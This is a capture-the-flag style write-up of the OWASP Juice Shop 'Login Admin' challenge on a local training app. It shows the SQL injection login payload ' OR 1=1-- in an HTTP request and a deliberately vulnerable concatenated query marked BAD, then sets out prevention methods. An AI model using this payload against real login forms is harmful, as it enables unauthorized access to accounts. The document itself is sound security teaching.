# OWASP Juice Shop — Login Admin (SQL Injection)

**Challenge:** Login Admin  
**Difficulty:** ★☆☆☆☆ (Easy)  
**Category:** Injection  
**Date Completed:** 8 December 2026  
**Status:** Solved

Also triggered: **Error Handling** challenge (provoking an unhandled 500 error).

---

## Goal of the Challenge

Log in to the application using the **administrator** account (`admin@juice-sh.op`).

---

## Discovered Vulnerability

**SQL Injection** in the login form (`POST /rest/user/login`).

The application concatenates user-supplied email and password directly into a SQL query without proper parameterization or escaping.

---

## HTTP Request Analysis

### Normal login request

```http
POST /rest/user/login HTTP/1.1
Host: localhost:3000
Content-Type: application/json

{
  "email": "test@example.com",
  "password": "test123"
}
```

### Malicious request (SQL Injection)

```http
POST /rest/user/login HTTP/1.1
Host: localhost:3000
Content-Type: application/json

{
  "email": "test@example.com' OR 1=1--",
  "password": "anything"
}
```

**Key observations from DevTools / Burp:**

- Endpoint: `/rest/user/login`
- Method: `POST`
- Content-Type: `application/json`
- When the payload is malformed or causes a database error → **HTTP 500 Internal Server Error** (triggers *Error Handling* challenge)
- When the payload successfully bypasses authentication → **HTTP 200** + JWT token for the admin user

---

## Explanation of the SQL Query

The backend (most likely) constructs a query similar to this:

```sql
SELECT * FROM Users 
WHERE email = 'USER_INPUT' AND password = 'USER_PASSWORD'
```

### Injected payload

```
email = test@example.com' OR 1=1--
```

### Resulting query after injection

```sql
SELECT * FROM Users 
WHERE email = 'test@example.com' OR 1=1--' AND password = 'anything'
```

**Breakdown:**

| Part                        | Meaning                                      |
|----------------------------|----------------------------------------------|
| `test@example.com'`        | Closes the original string                   |
| `OR 1=1`                   | Makes the condition always true              |
| `--`                       | Comments out the rest of the query (password check) |

Because `1=1` is always true, the database returns the **first user** in the table (which in Juice Shop is the administrator).

---

## Result of Exploitation

1. The application returns a valid JWT for the admin user.
2. The frontend stores the token and considers the user logged in.
3. Account menu shows: **admin@juice-sh.op**
4. Challenge **Login Admin** is marked as solved.
5. Sending a slightly broken payload (or observing the 500) also solves **Error Handling**.

---

## Screenshots

### Successful admin login

![Admin logged in](01-admin-logged-in.png)

### SQL Injection payload causing 500 error (Error Handling)

![SQLi payload](02-sqli-payload-error.png)

---

## Prevention Methods

### 1. Use Parameterized Queries (Prepared Statements)

**Node.js / Sequelize example (correct way):**

```js
const user = await User.findOne({
  where: {
    email: req.body.email,
    password: hash(req.body.password)
  }
});
```

Never do string concatenation:

```js
// BAD
const query = `SELECT * FROM Users WHERE email = '${email}' AND password = '${password}'`;
```

### 2. Input Validation & Sanitization

- Validate email format strictly.
- Reject input containing SQL metacharacters (`'`, `"`, `;`, `--`, `/*`, etc.) if it is not necessary.

### 3. Least Privilege

The database user used by the application should have only the minimum required permissions (no DROP, no file access, etc.).

### 4. Error Handling

Never return detailed database error messages to the client.  
Log them server-side and return a generic message:

```json
{ "error": "Invalid email or password" }
```

### 5. Web Application Firewall (WAF)

Can block common SQLi patterns as an additional layer, but should never be the only protection.

### 6. Use an ORM correctly

Most modern ORMs (Sequelize, TypeORM, Prisma, etc.) use parameterized queries by default — **if** you use their query builders instead of raw SQL.

---

## Key Takeaways

- Classic authentication bypass via SQL Injection is still extremely common.
- Even a simple `OR 1=1--` is enough when input is concatenated into the query.
- Always use parameterized queries / prepared statements.
- Detailed error messages help attackers (and also solve the Error Handling challenge).

---

## References

- [OWASP Juice Shop – Login Admin](https://pwning.owasp-juice.shop/companion-guide/latest/part2/injection.html)
- [OWASP – SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [OWASP – SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
